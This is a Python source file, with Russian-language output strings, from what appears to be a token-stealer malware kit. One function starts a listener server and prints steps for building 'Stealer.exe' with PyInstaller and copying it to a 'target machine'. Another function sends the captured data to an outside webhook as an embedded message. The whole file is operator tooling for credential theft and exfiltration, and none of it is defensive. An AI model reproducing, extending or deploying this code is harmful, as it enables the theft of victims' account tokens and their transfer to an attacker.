import requests
import subprocess
import sys
import os
import time
import shutil
import socket

def get_available_port(start=8000, end=8100):
    for port in range(start, end):
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            sock.settimeout(0.5)
            try:
                sock.connect(('127.0.0.1', port))
                continue
            except (ConnectionRefusedError, OSError):
                return port
    return None

def steal_token():
    print("Инициализация Stealer...")
    print("Запуск сервера в новом терминале...")
    
    try:
        project_dir = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
        port = get_available_port()
        if not port:
            print("Нет свободного порта для сервера")
            return
        cmd = f'cd "{project_dir}" && python -m uvicorn src.serve.serve:app --host 0.0.0.0 --port {port} --reload'
        
        if os.name == 'nt':
            subprocess.Popen(['cmd', '/k', cmd])
        else:
            terminals = ['gnome-terminal', 'xfce4-terminal', 'konsole', 'xterm', 'mate-terminal', 'alacritty', 'terminator', 'tilix', 'kitty', 'urxvt', 'x-terminal-emulator']
            launched = False
            
            for terminal in terminals:
                if shutil.which(terminal):
                    if terminal in ['xterm', 'urxvt']:
                        subprocess.Popen([terminal, '-e', 'bash', '-c', cmd + '; bash'])
                    elif terminal == 'konsole':
                        subprocess.Popen([terminal, '-e', 'bash', '-c', cmd + '; bash'])
                    else:
                        subprocess.Popen([terminal, '--', 'bash', '-c', cmd + '; bash'])
                    launched = True
                    break
            
            if not launched:
                subprocess.Popen(['setsid', 'bash', '-lc', cmd + ' >/dev/null 2>&1 &'])
                print("Сервер запущен в фоне, терминал не найден")
        
        print(f"Сервер запущен на порту {port}")
        time.sleep(2)
        print("Ожидание подключения от клиента...")
        print("Требуется собрать exe-файл Stealer и передать его на целевую систему.")
        print("Руководство:")
        print("1. Установите Python и PyInstaller.")
        print("2. Выполните в проекте: pyinstaller --onefile src/tools/Stealer.py")
        print("3. Скопируйте dist/Stealer.exe на целевую машину.")
    except Exception as e:
        print(f"Ошибка запуска сервера: {e}")

def send_to_webhook(webhook_url: str, data: dict):
    try:
        payload = {
            "embeds": [
                {
                    "title": "Stealer - Данные получены",
                    "description": f"```{data}```",
                    "color": 16711680
                }
            ]
        }
        requests.post(webhook_url, json=payload)
    except Exception as e:
        print(f"Ошибка отправки: {e}")
